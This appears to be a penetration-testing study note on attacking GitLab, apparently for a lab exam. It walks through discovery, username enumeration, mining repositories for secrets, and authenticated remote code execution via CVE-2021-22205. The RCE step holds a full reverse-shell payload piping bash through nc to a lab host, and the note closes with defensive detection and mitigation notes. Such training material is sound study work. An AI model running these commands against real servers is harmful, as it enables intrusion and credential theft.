# 🦊 GitLab
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ APPS_HUB]]

> [!TLDR]
> **WHEN:** A GitLab instance is discovered during internal or external reconnaissance (commonly on ports 80, 443, or 8081).
>
> **FLOW:** IDENTIFY INSTANCE → ENUMERATE VERSION/USERS → MINE PUBLIC REPOS → EXPLOIT KNOWN CVEs (e.g., ExifTool RCE)
>
> **PRIMARY CHECKS:** `/help`, `/explore`, user registration page, `searchsploit gitlab`, hardcoded credentials in `.env`/`config` files.
>
> **GOAL:** Extract sensitive data (SSH keys, API tokens, database passwords) from repositories or achieve authenticated Remote Code Execution (RCE) via known vulnerabilities.

---

## 🎯 OBJECTIVE

Systematically assess GitLab installations to uncover misconfigurations, enumerate valid users, and mine repositories for hardcoded secrets. When vulnerabilities are present, leverage authenticated RCE exploits (like CVE-2021-22205) to compromise the underlying host.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Service and version detection
nmap -sV -sC -p 80,443,8081 172.16.5.25

# Search for known GitLab exploits based on version
searchsploit gitlab <version>
```

## Manual

### Instance Identification
```bash
# Check for standard GitLab paths
curl -I http://gitlab.target.local/users/sign_in
curl -I http://gitlab.target.local/explore
curl -I http://gitlab.target.local/help  # Requires auth, but reveals version
```

> [!CHECK]  
> **Look for:**
> - The distinctive GitLab login page or fox logo.
> - Open user registration (`/users/sign_up`), which allows easy creation of an attacker-controlled account.
> - Publicly accessible projects under `/explore` or `/groups`.

---

# 🧭 02 — DECISION TREE

```text
                     GITLAB INSTANCE IDENTIFIED
                          │
                          ▼
                 Is Registration Open?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Create Attacker  Check Public Repos
              Account          (/explore)
                    │           │
                    └─────┬─────┘
                          ▼
                 Enumerate Version & Users
                 (/help, registration error messages)
                          │
                          ▼
                 Mine Repositories for Secrets
                 (.env, config/database.yml, *.pem, *.key)
                          │
                          ▼
                 Version Vulnerable to RCE?
                 (e.g., CVE-2021-22205 ExifTool)
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Execute RCE     Pivot using extracted
              (Reverse Shell) credentials/SSH keys
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — User Enumeration & Version Discovery

> [!WHEN]  
> You need to identify valid usernames or the exact GitLab version to find matching CVEs.

### EXPLOIT (User Enumeration)
If registration is open, the "Username is already taken" error leaks valid usernames.
```bash
# Use automated enumeration script (e.g., Exploit-DB 49821)
searchsploit -m ruby/webapps/49821.sh
chmod +x 49821.sh
./49821.sh --url http://gitlab.target.local:8081 --userlist /opt/useful/SecLists/Usernames/cirt-default-usernames.txt | grep "exists"
```

### EXPLOIT (Version Discovery)
1. Register an account or log in.
2. Navigate to `/help` (e.g., `http://gitlab.target.local/help`).
3. The version number is displayed at the bottom of the page (e.g., `GitLab 13.10.2`).

---

## Attack Vector 2 — Repository Mining for Credentials

> [!WHEN]  
> Public or internal repositories are accessible, and you are hunting for hardcoded secrets.

### EXPLOIT
1. Navigate to `/explore` to list accessible projects.
2. Use the built-in search bar or clone the repo locally:
   ```bash
   git clone http://gitlab.target.local/group/project.git
   cd project
   ```
3. Search for sensitive patterns:
   ```bash
   # Search for database credentials
   grep -rnw . -e "password" -e "postgres" -e "mysql"
   
   # Search for environment files and keys
   find . -name ".env" -o -name "*.pem" -o -name "id_rsa" -o -name "config.yml"
   
   # Check commit history for deleted secrets
   git log -p | grep -i "password\|api_key\|secret"
   ```

---

## Attack Vector 3 — Authenticated RCE (CVE-2021-22205)

> [!WHEN]  
> The GitLab instance is running a vulnerable version (11.9 to 13.8.8, 13.9 to 13.9.6, or 13.10 to 13.10.3) and you have a valid user account.

### EXPLOIT
This vulnerability exploits the `ExifTool` image processing library used when uploading avatars or attachments.

```bash
# 1. Download the exploit
searchsploit -m ruby/webapps/49951.py

# 2. Start a netcat listener
nc -nvlp 9001

# 3. Execute the exploit (requires valid credentials)
python3 49951.py -t http://gitlab.target.local:8081 \
                 -u forend \
                 -p Klmcargo2 \
                 -c 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/bash -i 2>&1|nc 172.16.5.200 9001 >/tmp/f'
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# Verify RCE context
whoami
# Expected: git or gitlab-www

# Verify credential extraction
cat config/database.yml | grep password
# Expected: postgres (or other extracted secret)
```

> [!SUCCESS]  
> A reverse shell is established, or sensitive credentials are successfully extracted from the repository.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> GitLab maintains extensive audit logs. Artifacts must be cleaned carefully.

### Action
```bash
# 1. Delete the attacker-created user account (if applicable)
# Navigate to Admin Area → Users → Delete

# 2. Remove any uploaded malicious files or projects
# Delete the project via the GitLab UI

# 3. Revert malicious commits (if you pushed to a repo)
# git reset --hard HEAD~1 && git push -f (Note: This leaves audit traces)
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
GITLAB ATTACK CHAIN
│
├── 1. Identify Instance (/users/sign_in, /explore)
├── 2. Check Registration → Create Account if open
├── 3. Enumerate Version (/help) & Users (registration errors)
├── 4. Mine Repositories → Search for .env, config, keys, passwords
├── 5. Check CVEs → CVE-2021-22205 (ExifTool RCE)
└── 6. Execute RCE → Reverse Shell → Cleanup
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Action |
|---|---|
| Version Check | Navigate to `/help` (requires auth) |
| User Enumeration | `./49821.sh --url <URL> --userlist /usr/share/wordlists/rockyou.txt` |
| Repo Secret Search | `grep -rnw . -e "password" -e "postgres" -e "api_key"` |
| Git History Search | `git log -p \| grep -i "password"` |
| ExifTool RCE | `python3 49951.py -t <URL> -u forend -p Klmcargo2 -c '<payload>'` |
| Common Default Paths | `/users/sign_in`, `/explore`, `/help`, `/admin` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection | Mitigation |
|---|---|---|
| User Enumeration | Spike in failed registration attempts with "Username taken" errors | Disable public user registration; implement CAPTCHA on sign-up. |
| Repository Mining | Unusual cloning activity or broad search queries by new users | Enforce strict repository visibility (Private by default); use GitGuardian/TruffleHog to scan for secrets. |
| ExifTool RCE (CVE-2021-22205) | WAF alerts on malformed DjVu image uploads; unexpected `exiftool` process execution | **Patch immediately**; upgrade ExifTool to >= 12.24; restrict file upload types. |
| Authenticated RCE | Audit logs showing project creation followed by immediate CI/CD or upload activity | Enforce MFA; restrict project creation to trusted users. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **GitLab is a credential goldmine.** Developers frequently commit `.env` files, database configs, and SSH keys directly into repositories. Even if RCE is not immediately possible, mining public or internal repos for hardcoded secrets often yields the keys to the kingdom (e.g., database passwords, cloud API keys). Always check if public registration is enabled—it’s the easiest way to gain the authenticated access required for many GitLab-specific exploits.

> [!TLDR]  
> **1. Find Instance → 2. Register Account → 3. Enumerate Version/Users → 4. Mine Repos for Secrets → 5. Exploit CVEs (ExifTool) → 6. Cleanup.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ APPS_HUB]]  ·  Manual home → [[README]]

